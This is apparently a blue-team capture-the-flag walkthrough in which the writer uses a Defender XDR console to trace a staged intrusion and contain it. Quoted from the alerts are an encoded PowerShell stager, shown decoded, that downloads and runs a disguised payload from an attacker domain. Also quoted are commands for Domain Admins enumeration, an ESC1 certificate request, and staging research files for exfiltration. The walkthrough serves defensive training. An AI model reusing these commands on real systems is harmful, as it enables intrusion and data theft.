
# OBJECTIVE 13 - Cold Trail #
| | |
|---|---|
| **Difficulty** | ❄️❄️ |
| **Category** | Blue team — DFIR / Defender XDR |
| **Tools** | Defender / SOC console |
| **Reference** | Incident analysis — [report §5](PENTEST-REPORT.md#5-incident-analysis--cold-trail-blue-team-objective) |
[Direct Link](https://gatexor.2026.holidayhackchallenge.com/)


## OBJECTIVE : ##
>Bow Ninecandle in the Antechamber has a security console full of red alerts. Sort the real ones from the noise, piece together who did what, and enter your answer in your badge. The console opens after five completed challenges and a full chat with Bow.



#

## HINTS: ##
<details>
  <summary>Hints provided for Objective 13</summary>
  
>-  Don't chase every red alert. Group the alerts into the incident they belong to, and sort them by time. The earliest one usually names the account or device everything else is about.
>-  When the dashboard summary runs out, query the raw events. Filter on the account or device you found and line them up by timestamp. The gaps in the story tell you where to look next.




</details>

#  

## PROCEDURE : ##

### Onboarding: size up the estate ###
>Open the Device Inventory (Assets > Devices) and report the total number of devices in the NP-SOC estate.

Just go the assets page and we can see that the Total number of assets is **154**

### Onboarding: locate the domain controller ###
>Find the primary domain controller np-dc-01 in the inventory and report its private IP address.

We can search for `np-dc-01` in the search box under Assets > Devices to see that its IP address is **10.10.2.10**


### Onboarding: walk the device timeline ###
>Open np-it-01 and use its Timeline. Find the PsExec (lateral-movement) activity and report its MITRE technique ID.

Search for `np-it-01` under Assets > Devices, click on its name and navigate to 'Timeline'.  Use the search box to find `psexec` and it returns a single event created on `Dec 21, 2026, 10:00:00 AM`.  The 'Additional Information' column lists the associated MITRE Sub-Technique as **T1021.002**

### Onboarding: filter the alert queue ###

>Open the Alerts queue and filter to Medium severity. One of the two Medium alerts flags a suspicious PowerShell command line: open it and name the .ps1 script that was executed.

Navigate back to the dashboard and go to Investigation & Response > Incidents & alerts > Alerts.  Use the drop-down filter to select 'Medium'.  This leaves us with two medium-severity alerts; "Suspicious PowerShell command line" and "Use of a known lateral-movement tool (PsExec).  For this objective we're interested in the first one - so click on its name and look at the information listed under the 'Command line' heading: `powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\ProgramData\NPSOC\Scripts\Invoke-WinterPatch.ps1" -Ring Production`.  So the name of the .ps1 script we're looking for is **Invoke-WinterPatch.ps1**.


### Onboarding: read the alert evidence ###
>Open the "Suspicious PowerShell command line" alert and report the user account that ran the script.

While on the same screen, just look at the 'User' field which reads `NORTHPOLE\pminstix` - so our answer to this objective is **pminstix**.

### Onboarding: read the attack story ###
>Open the Daily-triage incident and use the incident graph / attack story. Report the low-reputation IP address the workstation connected to.

Navigate back to the Dashboard and go to 'Incidents'.  Click on the 'Daily triage - routine activity review' incident and look at the incident graph.  You will see a public IP address with an exclamation mark on it that was accessed from np-wks-hr01.  This is the IP address we are looking for: **104.18.32.77**

### Triage: close out the daily queue ###

>You have reviewed every alert in the daily queue and confirmed each is benign, sanctioned activity. Close out your first shift: open the "Daily triage" incident and resolve the whole incident as a False positive. Resolving it closes all of its alerts at once, and completes your onboarding.
Open the alert and set its classification (Manage alert) to earn this objective.
Open the Daily triage incident, use Manage incident, set Status to Resolved and choose a False positive classification, then Save.

Just follow the steps int he objective to mark the incident as a 'False Positive' and resolve it.  However the moment we close the incident we get a pop-up alerting us to a new High-Severity Multi-Stage Intrusion incident!

<img width="586" height="309" alt="image" src="https://github.com/user-attachments/assets/7d2f73b8-9258-490b-a776-9ca9d1012993" />


### The way in ###
>Every intrusion starts with a single crack. Someone at the North Pole was tricked into letting the attacker in. Whose account was the first foothold?

We now have two high-severity incident and a low-severity 'Daily Triage' incident.  We can open the two high-severity ones and look at the alert timeline.  The one with the earliest alerts appears to have been triggered by actions performed by the user **wopenslae**.


### The quiet passenger ###
>Once inside, the attacker left something behind to do the real work, hiding in plain sight. Name the malicious program it staged and ran.

Looking at the incident graph for incident ID101 we can see that a file named **WebView2Host.exe** was dropped onto the workstation.


### Follow the whispers ###
>The hidden program phones home, but its handler's address is buried under layers of encoding. Peel them back and name where it calls.

Looking at the alerts captured for incident ID101, the alert 'Suspicious command in RunMRU registry' contains the following PowerShell command:
```
powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAJABoAD0AWwBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AFUAVABGADgALgBHAGUAdABTAHQAcgBpAG4AZwAoAFsAQwBvAG4AdgBlAHIAdABdADoAOgBGAHIAbwBtAEIAYQBzAGUANgA0AFMAdAByAGkAbgBnACgAJwBaAG4ASgB2AGMAMwBSAHMAYQBXADUAcgBMAFcATgBrAGIAaQA1AHcAYgBHAEYAdQBaAFgAUgBtAGMAbQA5AHoAZABDADUAcABZADMAVQA9ACcAKQApADsAYwB1AHIAbAAgACIAaAB0AHQAcABzADoALwAvACQAaAAvAGMAZABuAC8AdgAyAC8AYgBsAG8AYgAiACAALQBPAHUAdABGAGkAbABlACAAJABlAG4AdgA6AHAAdQBiAGwAaQBjAC8AYgBsAG8AYgA7AHMAbABlAGUAcAAgADEAMAA7AG0AbwB2AGUAIAAkAGUAbgB2ADoAcAB1AGIAbABpAGMALwBiAGwAbwBiACAAJABlAG4AdgA6AHAAdQBiAGwAaQBjAC8AVwBlAGIAVgBpAGUAdwAyAEgAbwBzAHQALgBlAHgAZQA7AHMAdABhAHIAdAAgACQAZQBuAHYAOgBwAHUAYgBsAGkAYwAvAFcAZQBiAFYAaQBlAHcAMgBIAG8AcwB0AC4AZQB4AGUAOwAkAGEAIAA9ACAAIgBcADQANQAuADkANAAuADMAMQAuADEANwA2AFwAYQAiACAAIAAgACAAIAAgACAAIAAgACAAIAAgACAAIAAgACAAIAAjACAASQAgAGEAbQAgAG4AbwB0ACAAYQAgAHIAbwBiAG8AdAAgAC0AIABWAGUAcgBpAGYAaQBjAGEAdABpAG8AbgAgAEkARAA6ACAAYQAxAGIAMgBjADMA
```

This is a  Base-64 encoded powershell command and I used [CyberChef](https://gchq.github.io/CyberChef/) to decode it using the following recipe `From_Base64('A-Za-z0-9+/=',true,true)` with the output encoded using UTF-16LE.

This gives us the following output:
```powershell
$ProgressPreference='SilentlyContinue';$h=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('ZnJvc3RsaW5rLWNkbi5wbGFuZXRmcm9zdC5pY3U='));curl "https://$h/cdn/v2/blob" -OutFile $env:public/blob;sleep 10;move $env:public/blob $env:public/WebView2Host.exe;start $env:public/WebView2Host.exe;$a = "\45.94.31.176\a"                 # I am not a robot - Verification ID: a1b2c3
```

We can see that this output contains yet another Base-64 string: `ZnJvc3RsaW5rLWNkbi5wbGFuZXRmcm9zdC5pY3U=` which when converted using the same recipe gives us: **frostlink-cdn.planetfrost.icu**.


### Casing the kingdom ###
>Inside now, the attacker went looking for a way up. From the foothold they quietly enumerated accounts, users, and group memberships until Defender for Identity flagged the reconnaissance. Which privileged group did they enumerate to find a target worth becoming?

We can now look at the next alert in our timeline; "Sensitive credential memory was read" and looking closely at the process tree we can see that the attacker used the malicious app they installed to call `net group "Domain Admins" /domain` - this enumerates the privileged **Domain Admins** group in active directory.

### Marked for impersonation ###
>The attacker studied the domain and quietly chose one identity worth becoming. Which privileged account did they set their sights on?

Further down in the process view for the same alert we can see the following command line: `certreq.exe -submit -config "np-ca-01.corp.northpole.com\NorthPole-CA" -attrib "SAN:upn=adm-evergreen@corp.northpole.com" C:\Users\Public\req.inf`.  This shows us that the attacker used the Windows Certificate Request utility (`certreq.exe`) to submit a certificate request to an Active Directory Certificate Services (AD CS) Certificate Authority (CA) whilst specifying the Subject Alternative Name (SAN) of the admin account **adm-evergreen**.  This triggered the next alert in our timeline: "Suspicious certificate request (ESC1).

### The skeleton key ###
>With a stolen identity in hand, the attacker reached for the one secret that unlocks the entire domain. Which account did they replicate?

We can now skip the next alert in the timeline and look at: "Suspected DCSync attack (replication of directory services)".  In the alert story we see a handy summary saying: _adm-evergreen requested Active Directory replication (DRSUAPI GetNCChanges) from np-dc-01.corp.northpole.com from a non-domain-controller host (np-wks-pz.corp.northpole.com), retrieving secrets for krbtgt and other principals — a DCSync attack._ So the account they replicated is **krbtgt**.


### A way back in ###
>Careful attackers never rely on a single door. What did this one leave behind to return later?

Now we should take a look at the alert witht the title "Suspicious additions to sensitive groups".  We can see that the attacker added a new user account to the Domain Admins group for persistence.  The user account in question is **svc-telemetry**.

### The sensitive files ###
>This was never about the workstations. The attacker came for the North Pole's most guarded work. Where did they take it from?

The next alert in the incident's timeline is "Sensitive data staged for exfiltration in an archive".  We can see that the attacker ran the following command to collect and compress the data they intended to exfiltrate: `powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Get-ChildItem \\np-research-01\Pyramid$ -Recurse -Include *.xlsx,*.ipynb,*.csv,*.docx | Compress-Archive -DestinationPath C:\Windows\Temp\np_research_archive.zip"`.  So the location they got the data from is **np-research-01**.

### Cut the connection ###
>The attacker's channel is still wide open. Shut it: block the external address they are using.
>Block the indicated entity in the incident graph (Actions > Add Indicator > Block) to earn this objective.

Going back to the Incident Graph view of incident ID102, we can simply click on the malicious IP address we identified earlier: `185.143.223.47`, then select Actions > Add Indicator.  Make sure that 'Block' is selected as a 'Response Action' and click Save.

### Contain the first device ###
>Cut the attacker off from where it all began: isolate np-wks-pz.
>Approve the matching action in the Action Center to earn this objective.

For this one we need to go to the 'Assets' screen and search for `np-wks-pz`, click on the workstation name, then click on the three-dot menu button at the top right and select **Isolate Device**.

### Stop the leak ###
>Data is still walking out the door: isolate np-research-01.
>Approve the matching action in the Action Center to earn this objective.
>Response actions can be taken from the Action Center or from the incident graph: isolate the device from either.

Go back to the dashboard and click on 'Action Center'.  You should now see an action named 'Isolate Device', just click the 'Approve' button to implement the isolation action and clear this objective.


### Lock them out ###
>Close the backdoor you uncovered: disable `svc-telemetry`.
>Approve the matching action in the Action Center to earn this objective.
>Response actions can be taken from the Action Center or from the incident graph: disable the account from either.

Go back to incident ID102 and find `svc-telemetry` in the incident graph.  Click on the user then click the three-dot menu button and select 'Disable Account'

This completes this objective and we are instructed to submit the C2 domain we discovered to close the case: **frostlink-cdn.planetfrost.icu**.

 #
[<<< Previous Objective (12 - Race Condition)](OBJECTIVE%2012%20-%20Race%20Condition.md)|.........................................................| [Next Objective (14 - Santa's Game of Ice) >>>](OBJECTIVE%2014%20-%20Santas%20Game%20of%20Ice.md)|
:-|--|-:



